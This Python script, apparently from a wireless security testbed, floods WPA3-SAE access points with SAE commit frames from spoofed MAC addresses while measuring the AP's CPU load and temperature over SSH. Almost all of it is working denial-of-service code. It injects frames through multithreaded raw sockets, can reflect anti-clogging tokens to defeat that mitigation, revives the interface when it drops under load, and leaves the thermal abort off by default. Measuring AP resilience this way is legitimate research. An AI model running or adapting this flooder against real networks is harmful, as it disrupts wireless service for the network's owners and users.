#!/usr/bin/env python3
"""
sae_flood.py — SAE commit flooding DoS with rate ramp + AP CPU measurement.

Floods syntactically-valid SAE commit frames (Auth algo=3, seq=1) with a
spoofed source MAC per frame. Optionally reflects the AP's anti-clogging
token (status 76) to defeat the standard mitigation. For each commit rate it
records the achieved send rate and, if --ap-ssh is given, the AP CPU load
(delta of /proc/stat over SSH) — yielding the CPU = f(rate) curve used to
compare resource-constrained IoT APs vs standard hardware.

Run ONLY against WPA3-SAE APs you control (e.g. the hostapd test AP).

Example:
  sudo python3 sae_flood.py -i wlx00c0cab5823c -b <ap_bssid> \\
      --threshold-test --ap-ssh root@192.168.50.1 \\
      -o ../results/sae_flood_iotap.csv
"""

import argparse
import csv
import subprocess
import threading
import socket
import time

import lib_testbed as L
from scapy.all import sendp, AsyncSniffer, Dot11Auth


def read_cpu_via_ssh(ssh_target):
    """Return (idle, total) jiffies from the AP's /proc/stat over SSH."""
    try:
        out = subprocess.run(
            ["ssh", "-o", "ConnectTimeout=3", "-o", "BatchMode=yes",
             ssh_target, "head -1 /proc/stat"],
            capture_output=True, text=True, timeout=5).stdout
        f = [int(x) for x in out.split()[1:]]
        idle = f[3] + (f[4] if len(f) > 4 else 0)
        return idle, sum(f)
    except Exception:
        return None


def read_temp_via_ssh(ssh_target):
    """AP SoC temperature (°C) from sysfs over SSH. None on failure. This is the
    THERMAL SAFETY read; the authoritative CPU/temp curve comes from the deferred
    node_collector (immune to SSH starvation when the AP CPU saturates)."""
    try:
        out = subprocess.run(
            ["ssh", "-o", "ConnectTimeout=3", "-o", "BatchMode=yes",
             ssh_target, "cat /sys/class/thermal/thermal_zone0/temp"],
            capture_output=True, text=True, timeout=5).stdout.strip()
        return round(int(out) / 1000.0, 1) if out.isdigit() else None
    except Exception:
        return None


def cpu_busy_pct(ssh_target, window=2.0):
    a = read_cpu_via_ssh(ssh_target)
    if a is None:
        return None
    time.sleep(window)
    b = read_cpu_via_ssh(ssh_target)
    if b is None:
        return None
    d_idle, d_total = b[0] - a[0], b[1] - a[1]
    if d_total <= 0:
        return None
    return round(100.0 * (1 - d_idle / d_total), 1)


class TokenReflector:
    """Sniffs Auth seq=1 status=76 (anti-clogging) and caches the token."""
    def __init__(self, iface, bssid):
        self.iface = iface
        self.bssid = bssid.lower()
        self.token = b""
        self._sniffer = None

    def _cb(self, p):
        if p.haslayer(Dot11Auth) and p.addr3 and p.addr3.lower() == self.bssid:
            a = p.getlayer(Dot11Auth)
            if a.algo == 3 and a.seqnum == 1 and a.status == 76:
                raw = bytes(a.payload)
                if len(raw) > 2:
                    self.token = raw[2:]  # after group id

    def start(self):
        self._sniffer = AsyncSniffer(iface=self.iface, prn=self._cb, store=False)
        self._sniffer.start()

    def stop(self):
        if self._sniffer:
            self._sniffer.stop()


def build_pool(bssid, n):
    """Pre-serialise n distinct SAE-commit frames (random spoofed MAC each) to raw
    bytes once, so the hot send loop never pays scapy's per-frame build cost."""
    return [bytes(L.craft_sae_commit(bssid, L.random_mac())) for _ in range(n)]


def _raw_socket(iface):
    """AF_PACKET raw socket bound to the monitor iface (injects radiotap frames
    far faster than scapy sendp -- the ~50ms/frame scapy cost was the rate cap)."""
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    s.bind((iface, 0))
    return s


_revive_lock = threading.Lock()
_last_revive = [0.0]


def _revive_iface(iface, channel):
    """The mt7921 monitor vif drops under sustained injection ('Network is down').
    A bare 'ip link up' does NOT bring it back; do a FULL monitor reset (down ->
    type monitor -> up -> channel). Debounced (1s) so 8 threads don't thrash it."""
    with _revive_lock:
        if time.time() - _last_revive[0] < 1.0:
            return
        L.set_monitor(iface, channel)
        _last_revive[0] = time.time()
    time.sleep(0.3)


def _sender(iface, channel, pool, rate_pt, stop_evt, counter, idx):
    interval = 1.0 / rate_pt if rate_pt > 0 else 0.0
    try:
        s = _raw_socket(iface)
    except (PermissionError, OSError) as e:
        print(f"[!] raw socket failed ({e}); thread {idx} idle")
        return
    n = len(pool)
    i = idx
    c = 0
    t_next = time.time()
    while not stop_evt.is_set():
        try:
            s.send(pool[i % n])
        except OSError:
            # monitor vif dropped under load -> revive iface and reopen the socket
            _revive_iface(iface, channel)
            try:
                s.close()
            except OSError:
                pass
            try:
                s = _raw_socket(iface)
            except OSError:
                time.sleep(0.2)
            t_next = time.time()
            continue
        i += 1
        c += 1
        if interval:
            t_next += interval
            dt = t_next - time.time()
            if dt > 0:
                time.sleep(dt)
    counter[0] = c
    s.close()


def flood_rate(iface, bssid, rate, duration, reflector=None, ap_ssh=None,
               threads=1, pool=None, channel=None):
    cpu = {"val": None}
    if ap_ssh:
        def sample():
            cpu["val"] = cpu_busy_pct(ap_ssh, window=min(duration, 3))
        t = threading.Thread(target=sample, daemon=True)
        t.start()

    start = time.time()
    if reflector or pool is None:
        # SLOW scapy path: live crafting (needed for anti-clogging token reflection)
        interval = 1.0 / rate if rate > 0 else 0.0
        sent = 0
        while time.time() - start < duration:
            token = reflector.token if reflector else b""
            sendp(L.craft_sae_commit(bssid, L.random_mac(), token=token),
                  iface=iface, verbose=False)
            sent += 1
            if interval:
                time.sleep(interval)
        elapsed = time.time() - start
    else:
        # FAST path: N threads, raw sockets, pre-built frame pool
        stop_evt = threading.Event()
        counters = [[0] for _ in range(threads)]
        rate_pt = (rate / threads) if rate > 0 else 0.0
        ths = [threading.Thread(target=_sender,
                                args=(iface, channel, pool, rate_pt, stop_evt,
                                      counters[k], k),
                                daemon=True) for k in range(threads)]
        for th in ths:
            th.start()
        time.sleep(duration)
        stop_evt.set()
        for th in ths:
            th.join(timeout=2)
        elapsed = time.time() - start
        sent = sum(c[0] for c in counters)

    if ap_ssh:
        t.join(timeout=5)
    return {
        "target_rate_fps": rate,
        "achieved_rate_fps": round(sent / elapsed, 1) if elapsed else 0,
        "frames_sent": sent,
        "duration_s": round(elapsed, 1),
        "ap_cpu_busy_pct": cpu["val"],
        "ap_temp_c": read_temp_via_ssh(ap_ssh) if ap_ssh else None,
        "timestamp": L.now_iso(),
    }


def main():
    p = argparse.ArgumentParser(description="SAE commit flooding (DoS)")
    p.add_argument("-i", "--interface", required=True, help="Attacker monitor iface")
    p.add_argument("-b", "--bssid", required=True, help="WPA3-SAE AP BSSID (yours)")
    p.add_argument("-c", "--channel", type=int, help="AP channel (sets monitor)")
    p.add_argument("-r", "--rate", type=int, default=0, help="Single rate fps (0=ramp)")
    p.add_argument("-d", "--duration", type=int, default=20, help="Seconds per rate")
    p.add_argument("--threshold-test", action="store_true",
                   help="Ramp rates over the achievable range (single MT7921AU caps "
                        "SAE-commit injection at ~100 fps)")
    p.add_argument("--rates", default="1,2,5,10,20,30,50,75,100")
    p.add_argument("--threads", type=int, default=8,
                   help="Parallel raw-socket sender threads (fast path)")
    p.add_argument("--pool-size", type=int, default=1024,
                   help="Distinct pre-built spoofed-MAC frames cycled by senders")
    p.add_argument("--reflect-token", action="store_true",
                   help="Reflect anti-clogging tokens (forces the slow scapy path)")
    p.add_argument("--ap-ssh", help="user@host of the AP to read CPU/temp via SSH")
    p.add_argument("--temp-abort", type=float, default=0.0,
                   help="Stop the ramp if AP SoC temp (°C) reaches this; 0 = disabled "
                        "(default). temp is still recorded -- it's the temp=f(rate) result")
    p.add_argument("--pause", type=int, default=10, help="Recovery pause between rates")
    p.add_argument("-o", "--output", default="sae_flood_results.csv")
    args = p.parse_args()

    L.require_root()
    if args.channel:
        L.set_monitor(args.interface, args.channel)

    reflector = None
    pool = None
    if args.reflect_token:
        reflector = TokenReflector(args.interface, args.bssid)
        reflector.start()
        print("[*] Anti-clogging token reflection ON (slow scapy path)")
    else:
        pool = build_pool(args.bssid, args.pool_size)
        print(f"[*] Fast path: {args.threads} threads, "
              f"{len(pool)} pre-built frames (raw socket)")

    rates = ([args.rate] if args.rate and not args.threshold_test
             else [int(x) for x in args.rates.split(",")])

    rows = []
    for rate in rates:
        print(f"[*] Flooding at {rate} fps for {args.duration}s ...")
        row = flood_rate(args.interface, args.bssid, rate, args.duration,
                         reflector=reflector, ap_ssh=args.ap_ssh,
                         threads=args.threads, pool=pool, channel=args.channel)
        print(f"    achieved={row['achieved_rate_fps']} fps  "
              f"AP_CPU={row['ap_cpu_busy_pct']}%  AP_temp={row['ap_temp_c']}C")
        rows.append(row)
        # optional thermal abort (disabled by default; the nodes handle the heat)
        if args.temp_abort > 0 and row.get("ap_temp_c") is not None \
                and row["ap_temp_c"] >= args.temp_abort:
            print(f"[!] AP temp {row['ap_temp_c']}C >= abort {args.temp_abort}C "
                  "— stopping ramp.")
            break
        if len(rates) > 1:
            print(f"    pausing {args.pause}s for AP recovery ...")
            time.sleep(args.pause)

    if reflector:
        reflector.stop()

    with open(args.output, "w", newline="") as f:
        w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
        w.writeheader()
        w.writerows(rows)
    print(f"\n[+] Results -> {args.output}")


if __name__ == "__main__":
    main()
